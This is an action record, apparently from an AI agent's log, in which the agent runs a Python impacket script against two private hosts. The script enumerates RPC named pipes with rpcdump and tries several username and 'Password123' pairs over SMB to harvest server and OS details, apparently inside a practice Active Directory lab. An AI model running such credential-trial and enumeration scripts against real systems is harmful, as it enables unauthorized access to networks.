# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~60s, 用 smbconnection+DCE/RPC 强制做 service bind 探测 EFS/lsarpc 拿到 domain info,或换 smb1 协议","directly_call_identifier":"smb_dcerpc_drsuapi_for_domain_22_23","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'PYEOF'\nimport os, sys, subprocess\nos.environ['OPENSSL_CONF'] = '/dev/null'\nfrom impacket.smbconnection import SMBConnection\n\n# 简化策略: 用 impacket-lookupsid 已确认 ACCESS_DENIED, 用 impacket-rpcdump 看 .22/.23 哪些 pipe 开放\n# 同时尝试直接 SMB1 Negotiate 看 server name / domain\nCREDS = [\n    ('192.168.56.22', 'admin', 'Password123'),\n    ('192.168.56.22', 'daenerys.targaryen', 'Password123'),\n    ('192.168.56.22', 'tyrion.lannister', 'Password123'),\n    ('192.168.56.23', 'admin', 'Password123'),\n    ('192.168.56.23', 'jon.snow', 'Password123'),\n    ('192.168.56.23', 'tyrion.lannister', 'Password123'),\n    ('192.168.56.23', 'arya.stark', 'Password123'),\n]\n\n# 路径1: impacket-rpcdump 列所有开放命名管道, 其中 lsarpc/samr/netlogon/browser 可被域内用户访问\nprint('=== impacket-rpcdump 列 .22/.23 开放命名管道 ===')\nfor host, user, pwd in CREDS[:1]:  # 只 .22 admin 一次就够, 管道列表是主机级\n    print(f'--- {host} {user}:{pwd} ---')\n    r = subprocess.run(['python3', '/home/djx/.local/bin/rpcdump.py', f'{user}:{pwd}@{host}'], capture_output=True, text=True, timeout=20)\n    # 只看协议 UUID 行 (不展开字段)\n    lines = r.stdout.split('\\n')\n    for ln in lines:\n        if 'MSRPC_UUID_' in ln or 'lsarpc' in ln.lower() or 'samr' in ln.lower() or 'netlogon' in ln.lower() or 'browser' in ln.lower() or 'svcctl' in ln.lower() or 'drsuapi' in ln.lower() or 'BackupKey' in ln.lower():\n            print(f'  {ln.strip()[:150]}')\n    if not r.stdout.strip():\n        print(f'  (no output, stderr={r.stderr[:200]})')\n\n# 路径2: 强制 SMB1 Negotiate 看 NativeOS/NativeLanMan (与 SMB3 不同)\nprint('\\n=== SMB1 Negotiate 抓 NativeOS / NativeLanMan ===')\nfor host, user, pwd in CREDS:\n    try:\n        s = SMBConnection(host, host, sess_port=445, timeout=6)\n        s.login(user, pwd, '', '', '')  # 这里用 SMB3 即可, 抓 server_name/OS\n        print(f'  *** {host} {user} -\u003e ServerName={s.getServerName()!r} OS={s.getServerOS()!r} NativeLanMan={s.getNativeLanMan()!r} NativeOS={s.getNativeOS()!r}')\n        s.close()\n    except Exception as e:\n        print(f'  - {host} {user}:{pwd} -\u003e ERR {str(e)[:80]}')\nPYEOF","timeout":60}}
```

